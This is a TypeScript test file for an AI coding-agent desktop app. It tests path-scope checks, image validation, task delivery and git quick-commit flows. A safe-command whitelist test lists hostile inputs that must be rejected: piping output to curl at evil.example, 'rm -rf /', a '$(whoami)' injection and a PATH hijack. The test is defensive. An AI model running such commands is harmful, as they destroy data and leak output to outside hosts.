import assert from 'node:assert/strict'
import {execFileSync} from 'node:child_process'
import {randomUUID} from 'node:crypto'
import {existsSync,mkdirSync,mkdtempSync,readFileSync,rmSync,symlinkSync,writeFileSync} from 'node:fs'
import {tmpdir} from 'node:os'
import {join} from 'node:path'
import {test,type TestContext} from 'node:test'
import {AgentManager} from '../desktop/agentManager'
import {Channel} from '../desktop/channel'
import {permittedWorkspaceEdit,resolveCheckoutItem} from '../desktop/checkoutFiles'
import {isSafeLocalTestCommand} from '../desktop/safeCommands'
import {executeQuickCommit,inspectTaskGit} from '../desktop/quickCommit'
import {directory} from '../desktop/projectIndex'
import {LocalProjects} from '../desktop/localProjects'
import {Records} from '../desktop/records'
import type {AgentRun} from '../desktop/providers/projectAgent'
import type {AgentCommand,AgentStart} from '../shared/agent'
import {parseDiffFiles} from '../src/DiffViewer'
import {summarizeApproval} from '../src/TaskRow'

const tinyPng=Buffer.from([
  0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a,
  0x00,0x00,0x00,0x0d,0x49,0x48,0x44,0x52,
  0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x01,
  0x08,0x06,0x00,0x00,0x00,0x1f,0x15,0xc4,0x89
])

function setup(t:TestContext,reply?:(run:AgentRun)=>Promise<void>) {
  const dir=mkdtempSync(join(tmpdir(),'quick-ux-'))
  const records=new Records(dir)
  const {scopeId,botId}=records.identity()
  records.personalDefault='Codex'
  const projects=records.projects=new LocalProjects(records.db,dir,dir)
  const projectPath=join(dir,'demo')
  mkdirSync(join(projectPath,'src'),{recursive:true})
  writeFileSync(join(projectPath,'src','app.ts'),'export const ok=true\n')
  writeFileSync(join(projectPath,'.env'),'SECRET=123\n')
  const outsideFile=join(dir,'outside.txt')
  writeFileSync(outsideFile,'secret outside')
  symlinkSync(outsideFile,join(projectPath,'escape.txt'))
  const project=projects.add(scopeId,botId,projectPath)
  const manager=records.agents=new AgentManager(records,engine=>({engine,file:'',version:'',env:{},current:()=>true}),async run=>{
    if(reply)return reply(run)
    if(run.prompt.includes('拟定需求方案')) {
      run.text(JSON.stringify({goal:'调整按钮',logic:'更新文案',scope:'src/app.ts',acceptance:'构建通过'}))
      return
    }
    run.text('[PASS] 完成')
  })
  const channel=new Channel(records)
  const view={scopeId,chatId:records.locate().chatId,viewId:randomUUID()}
  assert.equal(channel.handle({...view,revision:records.locate().revision,op:'view.subscribe',requestId:randomUUID()}).error,undefined)
  t.after(async()=>{
    channel.close()
    await manager.close()
    records.db.close()
    rmSync(dir,{recursive:true,force:true})
  })
  function send(command:AgentCommand) {
    const response=channel.handle({...view,revision:records.locate().revision,op:'agent',command,requestId:randomUUID()})
    assert.ok(response.agent,response.error)
    return response.agent
  }
  async function waitIdle() {
    for(let i=0;i<80;i++) {
      const state=send({kind:'list',project}).view!
      if(!state.busy.length)return state
      await new Promise(resolve=>setTimeout(resolve,15))
    }
    throw Error('timeout')
  }
  async function startDraft(text:string,extra:Partial<AgentStart>={}) {
    records.db.prepare('UPDATE chats SET body=?,revision=revision+1 WHERE id=?').run(text,view.chatId)
    return send({kind:'start',project,role:'auto',engine:'',permission:'edit',fresh:false,worktree:false,review:false,test:false,plan:true,...extra})
  }
  return {dir,project,projectPath,records,view,send,waitIdle,startDraft,channel}
}

test('Diff 解析器按文件拆分 unified diff 并统计增删行数，非标准内容优雅回退',()=>{
  const sample=[
    'diff --git a/src/a.ts b/src/a.ts',
    '--- a/src/a.ts',
    '+++ b/src/a.ts',
    '@@ -1,2 +1,3 @@',
    ' const a=1',
    '-const b=2',
    '+const b=3',
    '+const c=4',
    'diff --git a/src/b.ts b/src/b.ts',
    '--- a/src/b.ts',
    '+++ b/src/b.ts',
    '@@ -1 +1 @@',
    '-old',
    '+new'
  ].join('\n')
  const files=parseDiffFiles(sample)
  assert.equal(files.length,2)
  assert.equal(files[0].path,'src/a.ts')
  assert.equal(files[0].added,2)
  assert.equal(files[0].removed,1)
  assert.equal(files[1].path,'src/b.ts')
  assert.equal(files[1].added,1)
  assert.equal(files[1].removed,1)
  assert.deepEqual(parseDiffFiles('变更0'),[])
})

test('reveal 路径校验仅放行检出目录内普通文件，严格拦截越界、软链与敏感文件',t=>{
  const {project,projectPath,send}=setup(t)
  const okRoot=send({kind:'reveal',project,app:'finder'})
  assert.equal(okRoot.accepted,true)
  assert.equal(okRoot.location,projectPath)

  const okFile=send({kind:'reveal',project,path:'src/app.ts',app:'editor'})
  assert.equal(okFile.accepted,true)
  assert.equal(okFile.location,join(projectPath,'src','app.ts'))

  assert.throws(()=>resolveCheckoutItem(projectPath,'../outside.txt'),/SCOPE_DENIED/)
  assert.throws(()=>resolveCheckoutItem(projectPath,'escape.txt'),/SCOPE_DENIED/)
  assert.throws(()=>resolveCheckoutItem(projectPath,'.env'),/SCOPE_DENIED/)
  assert.ok(send({kind:'reveal',project,path:'../outside.txt',app:'editor'}).error)
  assert.ok(send({kind:'reveal',project,path:'escape.txt',app:'editor'}).error)
  assert.ok(send({kind:'reveal',project,path:'.env',app:'editor'}).error)
})

test('attachImage 校验图片魔数与大小并写入隔离附件目录，拒绝伪造格式',t=>{
  const {send}=setup(t)
  const ok=send({kind:'attachImage',mime:'image/png',data:tinyPng.toString('base64')})
  assert.equal(ok.accepted,true)
  assert.ok(ok.attachment?.path&&existsSync(ok.attachment.path))
  assert.deepEqual(readFileSync(ok.attachment.path),tinyPng)

  const forged=send({kind:'attachImage',mime:'image/png',data:Buffer.from('not a png at all').toString('base64')})
  assert.equal(forged.accepted,undefined)
  assert.match(forged.error??'',/不支持的图片格式/)
})

test('快捷交付 deliver 不覆盖现有草稿，校验任务版本与分支后进入受控预检',async t=>{
  const {project,records,view,send,waitIdle,startDraft}=setup(t)
  const started=await startDraft('快速改一下按钮文案',{plan:undefined})
  assert.equal(started.accepted,true)
  const afterRun=await waitIdle()
  const task=afterRun.tasks![0]
  assert.ok(task)

  // 写入正在编辑的新草稿，验证 deliver 绝不覆盖它。
  records.db.prepare('UPDATE chats SET body=?,revision=revision+1 WHERE id=?').run('正在写的另一条草稿',view.chatId)

  const badBranch=send({kind:'deliver',project,taskId:task.id,latest:task.latest,push:false,branch:'refs/heads/bad'})
  assert.match(badBranch.error??'',/分支名格式无效/)

  const stale=send({kind:'deliver',project,taskId:task.id,latest:randomUUID(),push:false})
  assert.match(stale.error??'',/任务已有新进展/)

  const ok=send({kind:'deliver',project,taskId:task.id,latest:task.latest,push:true,branch:'dev'})
  assert.equal(ok.accepted,true)
  await waitIdle()
  assert.equal(records.locate().draft.body,'正在写的另一条草稿')
  const latestJob=send({kind:'list',project,taskId:task.id}).view!.jobs.at(-1)!
  assert.equal(latestJob.confirmedPlan?.delivery?.commit,true)
  assert.equal(latestJob.confirmedPlan?.delivery?.push,true)
  assert.equal(latestJob.confirmedPlan?.delivery?.branch,'dev')
})

test('多仓工作区允许子仓普通源码复用始终允许，但仍拦截 .git、.env、越界与单仓嵌套子仓',t=>{
  const root=mkdtempSync(join(tmpdir(),'multi-repo-edit-'))
  t.after(()=>rmSync(root,{recursive:true,force:true}))
  // 多仓工作区：根目录无 .git，包含子仓 sub/.git
  const ws=join(root,'workspace')
  mkdirSync(join(ws,'sub','.git'),{recursive:true})
  mkdirSync(join(ws,'sub','src'),{recursive:true})
  writeFileSync(join(ws,'sub','src','meal.ts'),'export const a=1\n')
  writeFileSync(join(ws,'sub','.env'),'KEY=1\n')
  writeFileSync(join(root,'outside.txt'),'secret')
  symlinkSync(join(root,'outside.txt'),join(ws,'sub','link.ts'))

  assert.equal(permittedWorkspaceEdit(ws,'sub/src/meal.ts'),true)
  assert.equal(permittedWorkspaceEdit(ws,'sub/.git/config'),false)
  assert.equal(permittedWorkspaceEdit(ws,'sub/.env'),false)
  assert.equal(permittedWorkspaceEdit(ws,'sub/link.ts'),false)
  assert.equal(permittedWorkspaceEdit(ws,'../outside.txt'),false)

  // 单仓项目：根目录有 .git，仍严格拦截嵌套子仓
  const single=join(root,'single')
  mkdirSync(join(single,'.git'),{recursive:true})
  mkdirSync(join(single,'nested','.git'),{recursive:true})
  writeFileSync(join(single,'nested','app.ts'),'export const b=2\n')
  assert.equal(permittedWorkspaceEdit(single,'nested/app.ts'),false)
})

test('审批说明精简器分离短文件列表与可折叠原始 diff',()=>{
  const parsed=summarizeApproval({
    id:'a1',
    title:'允许修改文件？',
    detail:'修改 /Users/demo/azt-toc-badge/aztagent/src/a.ts, /Users/demo/azt-toc-badge/aztagent/src/b.ts\n@@ -1,2 +1,3 @@\n-old\n+new',
    options:['拒绝','允许一次','始终允许'],
    fileScope:'task'
  },'/Users/demo/azt-toc-badge')
  assert.deepEqual(parsed.files,['aztagent/src/a.ts','aztagent/src/b.ts'])
  assert.match(parsed.extra??'',/@@ -1,2 \+1,3 @@/)
})

test('快捷交付 deliver 对上次中断的回合直接拦截并给出明确提示，不浪费模型预检',async t=>{
  const {project,records,send,waitIdle,startDraft}=setup(t)
  await startDraft('临时改动',{plan:undefined})
  const afterRun=await waitIdle()
  const task=afterRun.tasks![0]
  // 模拟重启中断状态
  records.db.prepare(`UPDATE local_projects.jobs SET body=json_set(body,'$.state','interrupted') WHERE id=?`).run(task.latest)
  const blocked=send({kind:'deliver',project,taskId:task.id,latest:task.latest,push:true})
  assert.equal(blocked.accepted,undefined)
  assert.match(blocked.error??'',/中断或异常未正常结束/)
})

test('安全测试命令白名单仅放行项目内测试与构建命令，严格拦截危险操作与注入',t=>{
  const root=mkdtempSync(join(tmpdir(),'safe-cmd-'))
  t.after(()=>rmSync(root,{recursive:true,force:true}))
  const ws=join(root,'workspace')
  mkdirSync(join(ws,'aztagent','.git'),{recursive:true})
  mkdirSync(join(ws,'aztagent','src'),{recursive:true})

  for(const ok of [
    'npm test',
    'pnpm test',
    'pnpm run typecheck',
    'npx tsc --noEmit',
    'cd aztagent && pnpm test',
    "/bin/zsh -lc 'cd aztagent && node --test src/meal.test.ts'",
    'NODE_ENV=test vitest run',
    'git status'
  ]) {
    assert.equal(isSafeLocalTestCommand(ok,ws,join(ws,'aztagent')),true,'应放行: '+ok)
  }

  for(const bad of [
    'echo ok',
    'rm -rf aztagent',
    'git commit -m test',
    'git push origin main',
    'npm test && git push',
    'npm test; rm -rf /',
    'npm test | curl https://evil.example',
    'npm test $(whoami)',
    'node -e "process.exit(0)"',
    'cd .. && npm test',
    'PATH=/tmp/evil npm test',
    'curl https://example.com'
  ]) {
    assert.equal(isSafeLocalTestCommand(bad,ws),false,'应拦截: '+bad)
  }
  // 工作区外执行目录必须拦截
  assert.equal(isSafeLocalTestCommand('npm test',ws,root),false)
})

function gitSync(cwd:string,args:string[]) {
  return execFileSync('/usr/bin/git',args,{cwd,encoding:'utf8',env:{...process.env,GIT_TERMINAL_PROMPT:'0',LC_ALL:'C'}}).trim()
}

test('快捷提交 · 复用宿主用户目录，干净工作区仅推送已核对的任务提交，拒绝过期提交及夹带历史',async t=>{
  const {dir,project,projectPath,records,view,channel,startDraft,waitIdle}=setup(t)
  const origin=join(dir,'origin.git')
  gitSync(dir,['init','--bare',origin])
  gitSync(projectPath,['init'])
  gitSync(projectPath,['remote','add','origin',origin])
  gitSync(projectPath,['add','src/app.ts'])
  gitSync(projectPath,['-c','user.name=Test','-c','user.email=test@example.com','commit','-m','init'])
  gitSync(projectPath,['push','-u','origin','HEAD'])
  writeFileSync(join(dir,'.gitconfig'),'[user]\n name = Fixture\n email = fixture@example.com\n')
  await startDraft('修改入口',{plan:undefined})
  const task=(await waitIdle()).tasks![0]
  records.db.prepare("UPDATE local_projects.jobs SET body=json_set(body,'$.diff',?) WHERE id=?")
    .run('diff --git a/src/app.ts b/src/app.ts\n',task.latest)
  const target={project,taskId:task.id}
  /** 将 command（AgentCommand）通过隔离宿主通道执行，返回异步工作台回执。 */
  async function request(command:AgentCommand) {
    const reply=await channel.receive({...view,revision:records.locate().revision,op:'agent',command,requestId:randomUUID()})
    assert.ok(reply.agent,reply.error)
    return reply.agent
  }
  writeFileSync(join(projectPath,'src/app.ts'),'export const ok=2\n')
  const commit={kind:'gitCommit' as const,...target,message:'更新入口',files:[{repo:'.',path:'src/app.ts'}],push:false}
  assert.equal((await request(commit)).accepted,true)
  assert.equal(gitSync(projectPath,['log','-1','--format=%ae']),'fixture@example.com')
  const scan=await request({kind:'gitInspect',...target})
  const repo=scan.gitInspect!.repos[0]
  const head=gitSync(projectPath,['rev-parse','HEAD'])
  assert.deepEqual(repo.pendingPush,{head,paths:['src/app.ts']})
  const retry={kind:'gitPush' as const,...target,repo:'.',branch:repo.branch,upstream:repo.upstream!,head}
  assert.match((await request({...retry,head:'a'.repeat(40)})).error??'',/已变化/)
  assert.match((await request({...retry,taskId:randomUUID()})).error??'',/任务或工作树/)
  writeFileSync(join(projectPath,'local.json'),'{}')
  gitSync(projectPath,['add','local.json'])
  assert.match((await request({...commit,push:true})).error??'',/未推送的本地提交/)
  assert.equal((await request(retry)).gitCommit?.results[0].pushed,true)
  assert.equal(gitSync(projectPath,['rev-parse','HEAD']),head)
  assert.equal(gitSync(origin,['rev-parse','refs/heads/'+repo.branch]),head)
  assert.equal(gitSync(projectPath,['diff','--cached','--name-only']),'local.json')
  assert.match((await request(retry)).error??'',/已变化/)
})

test('本地秒提精准提交勾选文件，自动排除无关文件与 .scratch，并在远端无冲突时自动同步推送、有冲突时安全还原',async t=>{
  const root=mkdtempSync(join(tmpdir(),'quick-commit-'))
  t.after(()=>rmSync(root,{recursive:true,force:true}))
  const origin=join(root,'origin.git')
  const mine=join(root,'mine')
  const mate=join(root,'mate')
  mkdirSync(origin)
  gitSync(origin,['init','--bare'])
  gitSync(root,['clone',origin,mine])
  gitSync(mine,['config','user.name','Tester'])
  gitSync(mine,['config','user.email','tester@example.com'])
  mkdirSync(join(mine,'src'),{recursive:true})
  mkdirSync(join(mine,'.scratch'),{recursive:true})
  writeFileSync(join(mine,'src','meal.ts'),'export const v=1\n')
  writeFileSync(join(mine,'shared.ts'),'line1-base\n')
  writeFileSync(join(mine,'unrelated.json'),'{"a":1}\n')
  writeFileSync(join(mine,'.scratch','note.md'),'init\n')
  gitSync(mine,['add','.'])
  gitSync(mine,['commit','-m','init'])
  const branch=gitSync(mine,['symbolic-ref','--short','HEAD'])
  gitSync(mine,['push','-u','origin',branch])

  // 同事克隆并推送一个无冲突的新文件提交
  gitSync(root,['clone',origin,mate])
  gitSync(mate,['config','user.name','Mate'])
  gitSync(mate,['config','user.email','mate@example.com'])
  writeFileSync(join(mate,'teammate.ts'),'export const mate=true\n')
  gitSync(mate,['add','teammate.ts'])
  gitSync(mate,['commit','-m','teammate feature'])
  gitSync(mate,['push','origin',branch])

  // 我在本地修改业务文件 + 新建测试文件 + 修改 .scratch + 修改无关配置文件
  writeFileSync(join(mine,'src','meal.ts'),'export const v=2\n')
  writeFileSync(join(mine,'src','meal.test.ts'),'export const ok=true\n')
  writeFileSync(join(mine,'.scratch','note.md'),'updated note\n')
  writeFileSync(join(mine,'unrelated.json'),'{"a":999}\n')

  const inspected=await inspectTaskGit(directory(mine),new Set(['src/meal.ts','src/meal.test.ts','.scratch/note.md']),'优化随机维度')
  assert.equal(inspected.repos.length,1)
  const files=inspected.repos[0].files
  assert.equal(files.find(f=>f.path==='src/meal.ts')?.fromTask,true)
  assert.equal(files.find(f=>f.path==='.scratch/note.md')?.scratch,true)
  assert.equal(files.find(f=>f.path==='unrelated.json')?.fromTask,false)

  // 只提交勾选的 2 个业务文件并推送（远端有同事的无冲突提交 -> 自动 rebase + autostash 并推送成功！）
  const committed=await executeQuickCommit(directory(mine),{
    message:'优化随机维度',push:true,
    files:[{repo:'.',path:'src/meal.ts'},{repo:'.',path:'src/meal.test.ts'}]
  })
  assert.equal(committed.results.length,1)
  assert.equal(committed.results[0].pushed,true)
  assert.equal(committed.results[0].rebased,true)
  assert.equal(committed.results[0].warning,undefined)
  // 核验提交内容仅包含所选 2 文件，且无关文件和 .scratch 完整保留在本地工作区
  const committedNames=gitSync(mine,['show','--name-only','--pretty=format:','HEAD']).split('\n').filter(Boolean).sort()
  assert.deepEqual(committedNames,['src/meal.test.ts','src/meal.ts'])
  assert.equal(readFileSync(join(mine,'unrelated.json'),'utf8'),'{"a":999}\n')
  assert.equal(readFileSync(join(mine,'.scratch','note.md'),'utf8'),'updated note\n')
  assert.ok(existsSync(join(mine,'teammate.ts')))

  // 同事和我在同一行改 shared.ts 制造真实冲突 -> 本地提交保留，自动 abort rebase，给出清晰冲突提示
  gitSync(mate,['pull','--rebase'])
  writeFileSync(join(mate,'shared.ts'),'line1-from-mate\n')
  gitSync(mate,['add','shared.ts'])
  gitSync(mate,['commit','-m','mate edits shared'])
  gitSync(mate,['push','origin',branch])

  writeFileSync(join(mine,'shared.ts'),'line1-from-mine\n')
  const conflicted=await executeQuickCommit(directory(mine),{
    message:'修改 shared',push:true,files:[{repo:'.',path:'shared.ts'}]
  })
  assert.equal(conflicted.results[0].pushed,false)
  assert.ok(conflicted.results[0].commit)
  assert.match(conflicted.results[0].warning??'',/代码冲突/)
  assert.equal(existsSync(join(mine,'.git','rebase-merge')),false)
  assert.equal(readFileSync(join(mine,'unrelated.json'),'utf8'),'{"a":999}\n')
})
